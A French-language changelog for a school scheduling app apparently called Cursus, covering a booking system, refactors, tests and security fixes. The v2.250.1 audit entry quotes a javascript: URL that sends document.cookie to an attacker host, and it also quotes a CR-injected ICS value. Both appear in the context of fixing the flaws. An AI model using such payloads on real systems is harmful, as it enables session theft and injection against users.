- `color-mix(in srgb, var(--accent) X%, transparent)` pour tous les fonds
  doux (callout, stat-card accent, ms-pill ok). Plus aucun rgba/hex
  hardcode dans les nouveaux blocs.
- Reutilisation systematique des composants UI partages :
  `UiPageHeader`, `UiButton`, `SkeletonLoader`, `EmptyState`.

Tests : 1946 passants. Typecheck clean. Lint clean. check:design clean.

## v2.251.3 (2026-04-27)

### Split TabBooking : 673 lignes -> 1 orchestrateur + 3 sections

`TabBooking.vue` etait un monolithe de 673 lignes mixant 3 responsabilites
distinctes. Decoupage en 4 fichiers a responsabilite unique :

- `TabBooking.vue` (151 lignes) : orchestrateur leger. Instancie une seule
  fois `useBooking()`, gere le bandeau Microsoft + listeners socket, et
  delegue le rendu aux 3 sections via prop `booking`.
- `TabBookingEventTypes.vue` (585 lignes) : types de RDV + creation + lien
  public/Jitsi/lien nominatif/bulk + QR codes.
- `TabBookingAvailability.vue` (202 lignes) : grille hebdomadaire des
  disponibilites.
- `TabBookingMyBookings.vue` (164 lignes) : toggle vue calendrier/liste.

**Type partage `BookingHandle`** : nouveau type exporte par `useBooking.ts`
(`ReturnType<typeof useBooking>`) pour typer la prop `booking` sans
redeclarer chaque ref individuellement dans chaque enfant.

**A11y baseline** : `aria-pressed` sur les toggles Active/Public/Jitsi,
`aria-busy` sur le bouton de sauvegarde des disponibilites, paire
`role="tablist"`/`role="tab"` avec `aria-pressed` sur le toggle
calendrier/liste, libelles explicites sur tous les inputs `time` et bouton
supprimer (avec contexte de la valeur supprimee), `type="button"` sur tous
les boutons hors form.

**Tokens design system** :

- Tous les `var(--space-*)`, `var(--radius-*)`, `var(--motion-*)`,
  `var(--ease-*)`, `var(--focus-ring)` au lieu des valeurs hardcodees.
- Badges status (success/warning/danger) passent sur `color-mix(in srgb,
  var(--color-*) X%, transparent)` au lieu des hex.
- Palette d'identification des types (12 couleurs) explicitement marquee
  comme palette fixe (pas des tokens theme), commentee comme telle.
- Microsoft status dot : passe de `#22c55e` / `#94a3b8` vers
  `var(--color-success)` / `var(--text-muted)`.

Tests : 1946 passants (aucun nouveau, aucune regression). Typecheck clean.
Lint clean. check:design clean.

## v2.251.2 (2026-04-27)

### Tests useBooking + extraction helpers BookingFlow + a11y baseline

**Tests `useBooking.ts`** (35 tests, etait 0) :

- `fetchAll` (parallele, erreur reseau, ok=false par appel)
- `sortedBookings` (tri sans mutation), `rulesByDay` (groupage)
- `createEventType` (ok / erreur backend / exception)
- `toggleActive` (flip + patch local optimiste)
- `togglePublic` : cas critique du slug allonge cote backend (anti-enumeration), cas no-data fallback patch local, toast "active" vs "desactive"
- `toggleJitsi`, `getPublicUrl`, `deleteEventType` (avec confirm() = false / true / erreur)
- `generateLink`, `generateBulkLinks` (ratio dans le toast)
- `addSlot` (validation horaires invalides, id negatif), `removeSlot` (par reference)
- `saveAvailability` (serialisation sans id, refetch, reset savingAvailability sur exception)
- Socket listeners : `initSocketListeners` souscrit, `onBookingNew` toast + refetch, `disposeSocketListeners` idempotent
- `statusLabel`, `statusClass` (mapping + fallback)

**Extraction helpers purs** (`utils/bookingHelpers.ts` + 13 tests) :

- `toIso`, `fmtDateLong`, `fmtTime`, `detectUserTimezone`, `bookingErrorTitle`, `DAY_INITIALS_FR`.
- Auparavant inlines dans `BookingFlow.vue` (donc impossibles a tester directement). BookingFlow passe sur ces imports.
- Mutualisation : `useBooking` reutilise `SERVER_URL` depuis `useBookingApi` (etait redeclare).

**A11y baseline `BookingFlow.vue`** :

- `role="alert"` + `aria-live="assertive"` sur l'etat erreur, `role="status"` + `aria-live="polite"` sur loading et confirmation.
- `aria-label` sur les jours du calendrier ("lundi 27 avril 2026 (creneaux disponibles)") et `aria-pressed` sur le jour selectionne.
- `aria-label` sur les boutons de creneau ("Reserver 14:00").
- `aria-required="true"` sur les inputs requis du formulaire.
- `aria-busy` sur le bouton de soumission pendant la requete.
- `role="alert"` + `aria-live="polite"` sur les messages d'erreur captcha et backend.
- `aria-hidden="true"` sur les icones decoratives.
- `type="button"` explicite sur tous les boutons hors form (evite les submit non voulus).
- `novalidate` sur le form (validation custom via canSubmit).

Tests : 1946 passants (48 nouveaux). Typecheck clean. Lint clean.

## v2.251.1 (2026-04-27)

### Refacto booking : DRY composables + extraction BookingShell

Suite a l'audit du systeme de booking, extraction des duplications haute valeur :

**Nouveau composable `useBookingApi.ts`** (40 lignes) :

- Mutualise le wrapper `fetchWithTimeout` + parsing JSON + mapping AbortError/network qui etait duplique a l'identique entre `usePublicBooking` (wrapper `apiFetch`, 12 lignes) et `useCampaignBooking` (wrapper `api`, 12 lignes).
- Centralise la resolution `SERVER_URL` via env (etait redeclare dans les 2 fichiers).
- Expose `buildIcsUrl(basePath, bookingId)` reutilise par `usePublicBooking.icsUrl()`.
- Type `ApiResult<T>` partage : enveloppe `{ ok, data, error, code }`.

`usePublicBooking.ts` passe de 169 -> 144 lignes ; `useCampaignBooking.ts` passe de 136 -> 110 lignes. Total : ~50 lignes de duplication eliminees, signatures inchangees pour les callers.

**Nouveau composant `BookingShell.vue`** (30 lignes) :

- Coque visuelle (background, centrage, padding responsive, dark mode via `prefers-color-scheme`) qui etait dupliquee mot pour mot dans les 3 wrappers `BookingPublicView`, `BookingPublicEventView`, `BookingCampaignView`.
- Les 3 vues passent en wrappers minimaux (~10 lignes chacune au lieu de 30).

**Nouveaux tests (32)** :

- `useBookingApi.test.ts` : 10 tests sur le wrapper (success, ok=false, AbortError, TimeoutError, erreurs reseau, prefixage SERVER_URL, opts.method/headers, buildIcsUrl token+event).
- `usePublicBooking.test.ts` : 22 tests sur le composable public (modes token/event, encodage de l'identifiant, fetchEventInfo + erreurs, fetchSlotsRange parallele + dedup + tri, selectSlot/back, bookSlot avec contrats de payload differents par mode, icsUrl token vs event).

Tests : 1898 passants (32 nouveaux). Typecheck clean. Lint clean.

## v2.251.0 (2026-04-27)

### Tests booking + retrait Teams + refonte UX CampaignManager

**Tests booking & campagnes (72 nouveaux tests)** :

- `bookingFlow.test.ts` : 32 tests sur la logique pure de BookingFlow.vue (toIso, buildMonthGrid, slotsByDate, canSubmit, errorTitle, canGoPrev, auto-selection 1ere date dispo, pre-remplissage formulaire).
- `useCampaigns.test.ts` : 22 tests sur le composable de gestion des campagnes (CRUD, cycle de vie draft/active/closed, filtres calcules, refetch, toasts).
- `useCampaignBooking.test.ts` : 18 tests sur le composable etudiant (fetchInfo + booking existant, fetchSlots, selectSlot/back, payload tripartite, error mapping, AbortError).

**Retrait Teams de l'UI** :

- AgendaView : suppression du checkbox "Creer une reunion Teams + Outlook", du bouton "Rejoindre Teams" dans le panneau detail, du compteur Teams dans le hero jour/semaine, de l'entree Teams du context menu, des classes CSS `.ag-btn--teams`/`.ag-check-label`.
- SettingsIntegrations : carte renommee "Microsoft Outlook", description recentree sur la sync calendrier.
- TabBooking : retrait de la mention "Prend le pas sur Microsoft Teams meme si connecte".
- WidgetAgendaJour : retrait du bouton "Rejoindre Teams".
- WidgetQuickLinks : retrait du lien Teams par defaut.

L'integration Microsoft 365 OAuth reste en place pour la sync Outlook (sans creation de reunion Teams).

**Refonte UX/UI CampaignManager** :

- Passe entierement sur les composants UI partages : `UiCard` (avec `accentColor`), `UiPill` (tones semantiques), `UiButton` (avec loading), `EmptyState`, `Modal`, `useConfirm`.
- Tokens design respectes : `var(--space-*)`, `var(--radius-*)`, `var(--motion-*)`, `var(--ease-*)`. Plus aucun hex hardcode (passage a `color-mix(in srgb, var(--color-*) X%, transparent)`).
- Bandeau stats en haut (brouillons / actives / cloturees / ratio reservations).
- Palette couleurs restreinte (6 swatches brand) au lieu d'un picker hex libre.
- Selecteur jours en chip-toggle (style Calendly) au lieu d'un `<select>`.
- Toggle cards illustrees pour Tripartite et Jitsi avec description inline.
- Skeleton shimmer pendant le chargement.
- EmptyState avec CTA "Creer ma premiere campagne".
- Meta-chips par campagne (duree, tripartite, Jitsi auto, jours exclus).
- Progress bar semantique (muted < 25% → warning < 75% → success).
- Validation footer qui nomme les champs manquants.
- a11y : `role="radiogroup"`, `aria-checked`, `aria-expanded/controls`, `aria-labels`, `--focus-ring` partout.
- Confirmations unifiees via `useConfirm` (variant info/warning/danger).

Tests : 1866 passants (40 nouveaux campagnes + 32 nouveaux BookingFlow). Typecheck clean. Lint clean. check:design clean sur les fichiers modifies.

## v2.250.4 (2026-04-27)

### Fix : `window.api.onBookingNew is not a function` en mode web

Symptome : sur le build web (cursus.school via navigateur), plein d'onglets (Documents, Rendez-vous, etc.) plantaient avec `window.api.onBookingNew is not a function` ou variantes (`onBookingCancelled`, `onAuthExpired`, `onStatusChange`, `onPollUpdate`, `onLiveCodeUpdate`, ...). Cause : le shim `src/web/api-shim.ts` n'expose qu'un sous-ensemble du preload Electron. A chaque feature ajoutee au preload sans toucher au shim, le mode web casse.

**Fix immediat — handlers manquants** :

Ajout explicite dans le shim de `onBookingNew`, `onBookingCancelled` et `onAuthExpired`, plus le wiring socket `booking:new` / `booking:cancelled`.

**Fix structurel — Proxy fallback** :

`window.api` est maintenant wrappe dans un `Proxy` qui intercepte les proprietes inconnues et retourne un fallback degrade :

- `on*` / `off*` -> retourne un unsubscribe no-op `() => {}`
- `emit*` / `set*` / `clear*` -> retourne `undefined`
- Methodes async -> `Promise.resolve({ ok: false, error: 'Action non disponible sur le web', _webFallback: true })`

Chaque methode unknown est loggee une seule fois en console (`[api-shim] window.api.xxx() not implemented`) pour faciliter le debug ulterieur sans bruit. L'app continue a marcher gracefully au lieu de crasher.

**Compromis** : ce filet masque potentiellement de vraies regressions (une route renommee qui devrait fonctionner en web). Acceptable car le mode web reste secondaire et le warning console pointe immediatement vers la cause.

Tests : 42 passants (8 booking + 34 app store). Typecheck clean.

## v2.250.3 (2026-04-27)

### Fix : creation de campagne (suspect zod refine + log diagnostique)

Apres le durcissement v2.250.1, des utilisateurs voient "Erreur a la creation" au POST /api/bookings/campaigns. Sans access aux logs prod, fix preventif + amelioration du log pour un futur diagnostic.

**Fix probable** : le `refine()` zod ajoute sur `fallbackVisioUrl` interagissait possiblement mal avec `.optional().nullable()` en zod v4 quand le champ etait absent. Remplace par un `z.preprocess()` qui convertit `null` / `""` / `undefined` en `undefined` AVANT la chaine de validation. Applique aux 2 endroits (`teacherAdmin.js` et `campaigns.js`).

**Log diagnostique** : le handler POST `/campaigns` enveloppe la creation dans un try/catch qui logue `error`, `stack`, `payloadKeys` cote serveur. Le wrap masque le detail au client (anti-leak), mais on garde la trace serveur pour debug ulterieur.

## v2.250.2 (2026-04-27)

### Fix : bandeau "session expirée" qui reste collé après reconnexion

Symptome : un utilisateur recoit un 401 sur une requete (token JWT temporairement expire, race au demarrage), le bandeau rouge `Votre session a expire. Veuillez vous reconnecter.` s'affiche, `logout()` est appele, l'utilisateur se reconnecte (manuellement ou via `restoreSession` au reload). Mais `sessionExpiredMessage` n'etait jamais reset -> bandeau persistant alors que l'app marche.

**Fix** :

- `login()` et `restoreSession()` reset `sessionExpiredMessage.value = ''`. Une nouvelle session = pas de bandeau herite.
- Bouton de fermeture (×) sur le bandeau via `dismissSessionExpired()` expose par le store. L'utilisateur peut le fermer si la condition de declenchement persiste (ex: 401 sur une route polling en arriere-plan).
- Reorganisation : `sessionExpiredMessage` declare en haut du store (avec les autres refs d'etat) au lieu d'etre cache dans `initAuthExpiredListener`. Plus simple a auditer.

Tests : 34 tests app store passent. Typecheck propre.

## v2.250.1 (2026-04-27)

### Booking : durcissement post-audit (1 BLOQUANT + 5 IMPORTANT + 2 NICE)

Audit refacto + securite sur la stack booking v2.245-v2.250. Synthese des fixes :

**BLOQUANT — XSS via `joinUrl` dans tous les mails (B1)** :

- `<a href="${joinUrl}">` injecte la valeur sans whitelist de scheme ni escape attribut. Un prof posait `fallbackVisioUrl: "javascript:fetch('https://attacker/?c='+document.cookie)"` -> le mail HTML execute le payload chez l'etudiant + tuteur + co-prof a chaque clic.
- Fix : nouveau helper `safeHttpUrl(u)` (whitelist `^https?://`, parse via `URL`) dans `server/utils/escHtml.js`. Applique aux 5 templates (`sendBookingConfirmation`, `sendBookingCancellation`, `sendBookingReminder`, `sendBookingReschedule`, `sendCampaignInvite`, `sendTripartiteConfirmation`). Plus tous les `href` passent par `escHtml(safeHttpUrl(...))`.
- Defense en profondeur cote zod : `fallbackVisioUrl` dans `teacherAdmin.js` et `campaigns.js` refuse maintenant explicitement les schemes non-http(s) via `.refine()`.

**IMPORTANT** :

- **I2 — DELETE campagne avec bookings** : la suppression effacait l'event_type "fantome" qui faisait disparaitre les bookings historiques en cascade. Nouveau guard `countCampaignBookings()` rejette le DELETE si > 0 reservations confirmees, message clair "Cloture-la plutot".
- **I3 — captcha fail-open silencieux** : si `TURNSTILE_SECRET_KEY` disparait en prod (rotation rate, redeploy partiel), le captcha desactivait sans alerte. Ajout d'un `log.warn` au boot quand `NODE_ENV=production` et la var est manquante.
- **I5 — race condition double-launch** : double-clic sur "Lancer" envoyait potentiellement 2x les mails. Nouveau helper `transitionCampaignStatus(id, fromStatus, toStatus)` qui fait un `UPDATE ... WHERE id=? AND status=?` atomique ; si `changes() === 0`, on rejette avec 400.
- **I6 — slug enumerable si user-choisi long** : `ensurePublicSlug` n'allongeait que si `< 10 chars`. Un prof avec slug `cesi-rohan-2026` (15 chars) restait devinable. Le helper genere maintenant SYSTEMATIQUEMENT un suffixe `-XXXXX` (5 chars hex) sauf si le slug en porte deja un (idempotence).

**NICE-TO-HAVE** :

- **N2 — `escIcs` ne strippait pas `\r`** : un attendee `name = "X\rNEWHEADER:foo"` injectait une nouvelle property ICS. Regex etendue a `/\r\n|\r|\n/g`.

**Refactoring (impact propre)** :

- Code mort retire : `slotsByDate`, `weekStart` (refs/computed) dans `usePublicBooking.ts`, `slotsByDate`, `sortedDates` dans `useCampaignBooking.ts`. La refonte `BookingFlow.vue` recalcule son propre groupement, ces exports etaient orphelins.
- `fetchSlots(weekOffset)` (single-week) supprime de `usePublicBooking` au profit du `fetchSlotsRange(8)` deja en place.

**Tests** : 21/21 booking tests passent. Typecheck clean.

**Non traite dans ce patch** (a planifier) :

- Refactoring du service `bookingService.confirmBooking` pour mutualiser les 3 handlers POST `/book` qui dupliquent ~250 lignes (visio + ICS + email + reminder + socket). Effort 1/2 journee, faut une suite de tests d'integration d'abord.
- Renommage `bookings.teams_join_url` -> `bookings.visio_join_url` (la colonne contient deja du Jitsi). Migration + 9 callsites.
- Couverture tests campaigns/campaignPublic/jitsi (zero test sur ces routes nouvelles).

## v2.250.0 (2026-04-27)

### Booking : refonte UX/UI des pages publiques (style Calendly)

Les 3 pages publiques de reservation (`/book/:token`, `/book/e/:slug`, `/book/c/:token`) partagent maintenant un seul composant `BookingFlow.vue` avec un layout type Calendly :

- **Layout 2 colonnes** desktop (320px / flex). Gauche : recap permanent (host, titre, duree, visio, fuseau, description). Droite : selection ou formulaire. Sur mobile, passage en 1 colonne.
- **Calendrier mensuel** au lieu d'une grille semaine. Navigation prev/next (sans retour avant le mois courant). Les jours avec creneaux sont colores et cliquables ; les autres sont grises et bloques. Date selectionnee mise en evidence en aplat accent.
- **Slots verticaux** a droite du calendrier, scroll si liste longue, selection en 1 clic.
- **Etape details epuree** : recap RDV en colonne gauche avec bouton "Modifier le RDV" qui retourne au calendrier ; formulaire reduit avec champs nom/email pre-remplis et grise quand l'utilisateur est deja identifie (mode token et campagne). Le formulaire s'adapte au tripartite (separateur "Tuteur entreprise" + 2 champs additionnels).
- **Confirmation centree pleine largeur** : icone success, recap card, boutons "Rejoindre la visio" + "Ajouter au calendrier" (ICS).
- **Captcha Cloudflare Turnstile** (mode event uniquement) integre proprement dans l'etape details, reset automatique apres erreur backend.
- **Fuseau horaire** : detecte automatiquement via `Intl.DateTimeFormat()` et affiche dans le recap + la confirmation.

**Refactoring** :

- Nouveau composant `BookingFlow.vue` qui encapsule toute la logique d'affichage (calendrier mensuel, slots, formulaire, captcha, confirmation).
- Types partages dans `bookingFlow.types.ts` (BookingFlowInfo, BookingFlowResult, BookingFlowSubmitPayload).
- `BookingPage.vue` et `BookingCampaignView.vue` deviennent de simples wrappers qui plug leur composable (`usePublicBooking`, `useCampaignBooking`) sur le flow.
- Nouveau helper `fetchSlotsRange(weeks)` dans `usePublicBooking` qui charge 8 semaines en parallele a l'arrivee. Le calendrier mensuel a directement tous les slots du mois courant + suivant sans pagination.

**Impact code** :

- Suppression d'environ 700 lignes de markup/style dupliquees entre les 3 vues.
- Aucun changement backend ni de schema, uniquement frontend.
- Comportements existants preserves : token nominatif, lien public ouvert avec captcha, campagne tripartite avec ICS.

## v2.249.0 (2026-04-27)

### Booking : Campagnes de RDV (visites tripartites planifiees)

Nouveau primitif "Campagne" : un prof cree une periode bornee (ex: 5-26 mai), definit ses plages hebdo (Mar/Jeu 14h-17h), choisit une promo cible. Cursus pre-genere une invitation par etudiant et envoie un mail au lancement. Chaque etudiant reserve son creneau via un lien personnel `/book/c/:token`. Mail de confirmation tripartite (etudiant + tuteur entreprise + prof) avec ICS attache (METHOD:REQUEST) compatible Outlook/Gmail/Apple sans dependre d'OAuth Microsoft.

**Workflow prof, en clics minimaux** :

1. Onglet Rendez-vous -> bouton "Nouvelle campagne"
2. Formulaire : titre + promo + duree + periode (J0 a J0+21 par defaut) + 1 plage hebdo + tripartite + email de notif. Pre-rempli intelligemment (3 prochaines semaines, mardi 14-17h).
3. "Creer" -> Cursus genere automatiquement les invitations pour la promo.
4. "Lancer (N mails)" -> envoi en lot. Statut passe en `active`.
5. Tableau de suivi : "12/24 reserve" + barre de progression + bouton "Relancer les non-reserves".

**Workflow etudiant** :

1. Mail recu avec lien personnel (`/book/c/:token`).
2. Page le reconnait par son token : nom + email pre-remplis, pas de saisie.
3. 1 clic sur un creneau dispo.
4. Si tripartite : saisit nom + email tuteur entreprise.
5. Confirmation -> mail tripartite avec invitation calendrier .ics.

**Backend** :

- Migration v85 : tables `booking_campaigns` + `booking_campaign_invites`. Campagne = event_type "fantome" auto-cree (slug `__campaign_*`, filtre des listes publiques) + periode + regles JSON.
- Routes admin : CRUD + `launch` + `remind` (relance les pending uniquement) + `close`.
- Routes publiques : `/api/bookings/public/campaign/:token/(info|slots|book)`. Le token resoud le student, pas de saisie redondante.
- Email `sendCampaignInvite` (lien personnel) et `sendTripartiteConfirmation` (3 destinataires + ICS attache).
- ICS etendu : support `attendees`, `METHOD:REQUEST`, `organizer`, UID stable -> Outlook propose Accepter/Refuser sur l'invitation.
- Reutilise `generateSlots` existant en passant `daysCount` = duree de la campagne ; ne re-implemente rien.
- Visio : Jitsi Meet par defaut (chaque RDV = lien unique non devinable).

**Frontend** :

- `useCampaigns` (CRUD + launch/remind/close) et `useCampaignBooking` (page publique etudiant).
- `CampaignManager.vue` : section dans onglet Rendez-vous, expand/collapse par campagne, modal de creation, tableau de suivi avec compteurs et statuts par etudiant.
- `BookingCampaignView.vue` : page `/book/c/:token` avec creneaux groupes par jour, formulaire tuteur si tripartite, ecran de confirmation.

**Tests** :

- 1600 tests backend passent (incluant la suite booking complete).
- 1794 tests frontend passent (les unhandled exceptions canvas-confetti dans les tests `useStudentDeposit*` sont resolues via mock dans `tests/frontend/setup.ts`).

## v2.248.0 (2026-04-27)

### Booking : Jitsi Meet en alternative libre a Teams

Avant : la visio etait soit Microsoft Teams (necessite tenant Azure AD + licence M365 Business), soit une URL fallback statique manuelle. Pas d'option libre out-of-the-box.

Maintenant : nouveau flag `use_jitsi` sur `booking_event_types`. Quand actif, Cursus genere automatiquement un lien Jitsi Meet unique (slug aleatoire 16 chars hex, 64 bits d'entropie) a chaque reservation. Prend le pas sur Teams meme si Microsoft est connecte cote prof.

**Pourquoi Jitsi** :

- Libre (Apache 2.0), gratuit, pas de compte requis cote etudiant.
- API Graph Teams `OnlineMeetings.ReadWrite` n'est pas accessible aux comptes Microsoft personnels (Outlook.com gratuit) — Jitsi resout cette friction pour les profs sans tenant pro.
- Self-hostable plus tard sans toucher au code applicatif (var d'env `JITSI_BASE_URL`).

**Backend** :

- Migration v84 : `booking_event_types.use_jitsi INTEGER NOT NULL DEFAULT 0`.
- Helper `server/utils/jitsi.js` : `generateJitsiUrl()` genere `<JITSI_BASE_URL>/cursus-<random16hex>`. Default `https://meet.jit.si`.
- `publicBooking.js` : nouvelle priorite visio (Jitsi > Teams > fallback URL) sur les 2 routes de reservation (token nominatif + lien public).
- L'URL Jitsi est stockee dans `bookings.teams_join_url` (champ deja utilise pour Teams) — pas de migration de schema cote bookings.
- Le lien Jitsi est inclus dans l'email de confirmation et l'evenement ICS, comme avant pour Teams.

**Frontend** :

- `useBooking.ts` : helper `toggleJitsi(et)` avec toast informatif.
- `TabBooking.vue` : toggle "Visio Jitsi Meet" dans le bloc deplie de chaque type d'evenement, au-dessus du toggle "Lien public ouvert".
- `EventType` interface ajoute `use_jitsi: number`.

**Cas d'usage typique** :

Prof sans compte Azure AD pro -> active `use_jitsi` sur ses types d'evenements -> chaque etudiant qui prend RDV recoit un lien Jitsi unique dans son mail de confirmation. Aucun setup Microsoft requis. La visio fonctionne dans Chrome/Firefox/Safari sans installation.

## v2.247.0 (2026-04-27)

### Booking : Cloudflare Turnstile sur le lien public

Cloture le BLOQUANT identifie par l'audit securite v2.245 ("Cursus utilisable comme relais email/spam"). On ajoute un captcha invisible Cloudflare Turnstile sur la route `POST /api/bookings/public/event/:slug/book`.

Pourquoi Turnstile et pas hCaptcha / reCAPTCHA :

- Gratuit sans plafond, pas de tracker tiers, RGPD-friendly.
- Invisible la plupart du temps (cookie navigateur, telemetrie passive). Une vraie personne ne voit jamais de challenge.
- Pas de dependance npm cote backend ni frontend (script charge a la demande, API HTTP simple).

**Backend** :

- Helper `verifyTurnstile(token, ip)` dans `publicBooking.js` : appelle `https://challenges.cloudflare.com/turnstile/v0/siteverify` avec timeout 5s.
- "Fail closed" : si l'API Turnstile est injoignable, on refuse la reservation (sinon un attaquant pourrait bypass en sabotant la connexion sortante).
- Activation conditionnelle : si `TURNSTILE_SECRET_KEY` n'est pas dans l'env, le check est skippe (mode dev / tests).
- Schema zod `publicBookSchema` etend avec `captchaToken: z.string().optional()`. Reponse 400 + `code: 'captcha_failed'` en cas d'echec.

**Frontend** :

- `BookingPage.vue` charge `https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit` a la demande quand on entre dans l'etape "details", uniquement en mode `event` (lien public ouvert) et uniquement si `VITE_TURNSTILE_SITE_KEY` est definie au build.
- Bouton "Confirmer le rendez-vous" disabled tant que le widget n'a pas emis son token.
- Le widget est reset apres un echec backend pour forcer une nouvelle verification.
- Cleanup automatique a `onBeforeUnmount` (pas de leak DOM).

**Configuration** :

Documentee dans `server/.env.example`. Obtenir une paire site-key / secret-key gratuitement sur `dash.cloudflare.com` -> Turnstile. La site-key est exposee dans le bundle (publique), la secret-key reste cote serveur.

**Effet sur l'attaque "relay email"** :

L'attaquant doit desormais resoudre un challenge Turnstile par reservation. Cloudflare bloque les UA scrapers, les datacenter IPs et les sessions sans empreinte navigateur coherente. Le cout passe d'un POST gratuit a une charge non triviale (orchestration headless + rotation residentielle), suffisant pour decourager le scenario decrit dans l'audit.

## v2.246.0 (2026-04-27)

### Booking : durcissement du lien public (post-audit)

Audit securite + UX du mode "lien public ouvert" introduit en v2.245. 3 categories de fixes.

**Anti-spoofing (subject Outlook + body)** :

- Nouveau helper `sanitizePlainText()` dans `server/utils/escHtml.js` : strippe CR/LF/TAB (injection d'en-tetes RFC5322), caracteres de controle ASCII, zero-width (U+200B..U+200F), marques bidi (U+202A..U+202E, U+2066..U+2069) et BOM (U+FEFF).
- `attendeeName` (lien public) et `tutorName` (lien token nominatif) passes par `sanitizePlainText` des l'entree, refus avec 400 si le nom devient vide apres sanitize.
- Subject Outlook utilise desormais `sanitizePlainText` au lieu de `escHtml` (le subject n'est pas du HTML : `escHtml` introduisait `&amp;` litteraux dans les noms et n'eliminait pas les CR/LF).

**Anti-enumeration de slug** :

- Activation de `is_public` cote backend : si le slug courant est inferieur a 10 caracteres, il est automatiquement allonge avec un suffixe hex de 5 caracteres (ex: `jean` -> `jean-a3f2c`). Empeche l'enumeration par dictionnaire de prenoms / noms courts.
- Le toast cote prof annonce explicitement le nouveau slug (`Lien public active. Slug allonge en "jean-a3f2c" pour la securite.`).
- `slug` ajoute a la liste blanche du `updateEventType` model.

**UX page etudiant** :

- Placeholder email passe de `email@entreprise.com` a `prenom.nom@exemple.fr` en mode public ouvert (la page n'est plus exclusivement pour les tuteurs entreprise).
- Inputs nom + email avec `autocomplete="name"` / `autocomplete="email"` et `id`/`for` corrects pour autofill mobile + a11y.
- Backend distingue 4 codes d'erreur (`invalid_link`, `not_found`, `closed`, `inactive`) au lieu d'un message generique. La page etudiant affiche un titre et un sous-texte adaptes (ex: "Reservations fermees" + "Si tu attendais une reponse de cet enseignant, contacte-le directement").

**Reste BLOQUANT non resolu** : pas de CAPTCHA. Cursus reste theoriquement utilisable comme relais email (envoi de mails de confirmation a des tiers via slug devine + email arbitraire). Mitigation operationnelle pour l'instant : limites de rate (20 req/min/IP, 30 req/min/slug) + slug allonge. CAPTCHA / hCaptcha a ajouter en v2.247 si signal d'abus detecte.

## v2.245.0 (2026-04-27)

### Booking : lien public ouvert (Calendly classique)

Avant : chaque RDV necessitait un token nominatif genere pour un etudiant precis (lien personnel a chaque destinataire).
Maintenant : un type d'evenement peut etre marque `is_public` pour exposer une page publique unique a partager a tout le monde, sans inscription Cursus.

**Backend** :

- Migration v83 : `booking_event_types.is_public INTEGER NOT NULL DEFAULT 0`.
- Nouveau modele `getPublicEventTypeBySlug(slug)` (refuse si `is_active = 0` ou `is_public = 0`).
- Routes publiques `GET /api/bookings/public/event/:slug`, `GET /event/:slug/slots`, `POST /event/:slug/book` et `GET /event/:slug/booking/:id/ics`.
- Reservation publique = `student_id = 0` (sentinelle, pas de FK), seuls `tutor_name` / `tutor_email` portent les coordonnees du visiteur.
- Rate limiter dedie par slug (`30 req/min/slug`) en plus du limiter IP (`20 req/min/IP`).
- Integration Microsoft inchangee : creation Teams + Outlook + email de confirmation se declenche quand le prof a connecte son compte.
- `getBookingByCancelToken` en LEFT JOIN sur `students` pour supporter les RDV publics ; `cancellation` redirige le rebookUrl vers `/book/e/:slug` au lieu de regenerer un token nominatif.
- Route admin `GET /api/bookings/event-types/:id/public-link` pour previewer l'URL avant activation.

**Frontend** :

- Composable `usePublicBooking(identifier, mode)` : `mode = 'token'` (lien nominatif, defaut) ou `'event'` (lien public ouvert).
- Vue `BookingPublicEventView.vue` montee sur la route hash `/book/e/:slug`.
- `TabBooking.vue` : nouvelle section "Lien public ouvert" dans le bloc deplie de chaque type d'evenement, avec toggle on/off, URL, bouton "Copier" et QR code.
- Helpers `togglePublic(et)` et `getPublicUrl(et)` exposes par `useBooking`.

## v2.202.0 (2026-04-20)

### Drag-drop : composable modernise + composant unifie

Amelioration du design du composable `useSimpleFileDrop` et extraction d'un composant `<FileDropZone>` pret a l'emploi.

**Composable `useSimpleFileDrop` v2** :

- **Drag counter** interne : plus de flicker `isDragOver` quand la souris passe sur les enfants de la zone (bug classique du `dragenter`/`dragleave` qui se declenchent pour chaque descendant).
- **Machine a etats** : `status = 'idle' | 'drag-over' | 'processing' | 'success' | 'error'`. Les consumers peuvent peindre une animation differente par etat.
- **Auto-reset** apres succes/erreur (`successResetMs`, defaut 1.5s) pour animer un flash "depot recu" sans boilerplate.
- **Bindings object** : `v-bind="drop.bindings"` remplace le cablage des 4 handlers. API plus courte.
- **Disabled reactif** : passe un `Ref<boolean>` / `ComputedRef<boolean>` pour bloquer dynamiquement (ex: tant que le promoId n'est pas choisi).
- **`requireElectronPath`** : option pour rejeter les drops web quand l'app a besoin d'un path filesystem.
- **Handlers async + gestion d'erreur** : si le `onDrop` throw, status passe a 'error' + toast. Plus silencieux.
- **API legacy preservee** : `isDragOver`, `onDragEnter/Over/Leave`, `onDrop` restent exposes, aucun breaking change pour les consumers v2.201.

**Composant `<FileDropZone>`** (`@/components/ui/FileDropZone.vue`) :

- Zone de drop pre-stylee, accessible (role button, keyboard Enter/Space, aria-busy).
- Props : `accept`, `allowedExtensions`, `maxBytes`, `multiple`, `disabled`, `label`, `hint`, `dragOverLabel`, `processingLabel`, `successLabel`, `variant` (`default` | `compact`), `requireElectronPath`.
- Icones automatiques par status (Upload / Loader2 / CheckCircle2 / AlertCircle).
- Animations : halo + scale en drag-over, flash en success, shake en error. `prefers-reduced-motion` respecte.
- Slot `#icon` pour override.
- ImportStudentsModal migre comme demo (supprime ~30 lignes de CSS + markup inline).

## v2.201.0 (2026-04-20)

### Drag-and-drop partout + composable moderne

Audit UX/UI : apres le drag-drop du depot etudiant (v2.200), scan complet des surfaces d'upload (etudiant + prof) pour combler les trous. Extraction d'un composable centralise et modernise.

**Composable `useSimpleFileDrop`** modernise :

- API unifiee a base d'array `FileDropItem[]` (single ou multi-file).
- Chaque item expose `path` (Electron), `file` (objet File brut pour FileReader / FormData), `name`, `size`, `type` (MIME).
- Validation declarative : `maxBytes`, `allowedExtensions`, `accept` MIME pattern (`'image/*'`, `'application/pdf'`, etc.).
- Support `multiple: true` pour le multi-file.
- Fallback propre si `file.path` Electron indispo (toast d'erreur clair).

**Surfaces equipees** :

- **`RessourcesModal`** (prof ajoute ressource a un travail) : zone cliquable + drop. Pre-remplit le nom si vide.
- **`ImportStudentsModal`** mode CSV : zone drop visible dans le body + validation extension `.csv`/`.txt`. Skip le dialog natif.
- **Preload `importStudents(promoId, path?)`** : accepte path optionnel pour drag-drop, backward-compat avec les callers existants.
- **Photo de profil** (`SettingsAccount` + `LoginOverlay` register form) : l'avatar lui-meme devient drop-zone. Accept `image/*`, max 5 Mo. Lit via `FileReader` et set le data URI. Badge "Deposer ici" + halo accent au drag-over.
